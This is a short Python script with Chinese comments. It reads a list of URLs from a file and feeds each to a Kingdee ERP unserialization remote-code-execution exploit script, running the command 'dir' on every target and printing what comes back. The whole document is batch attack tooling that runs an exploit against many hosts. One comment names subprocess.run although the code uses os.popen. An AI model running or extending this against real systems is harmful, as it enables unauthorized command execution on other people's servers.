import os
with open('urls.txt', 'r', encoding='utf-8') as file:  
    urls = [line.strip() for line in file]  # 读取每一行，并去除行尾的空白字符（如换行符）  
for url in urls: 
    # 要执行的Python命令
    command = "python .\Kingdee-erp-Unserialize-RCE.py -u "+url+" --cmd 'dir'"
    # 使用subprocess.run执行命令
    a = os.popen(command)
    print(a.read())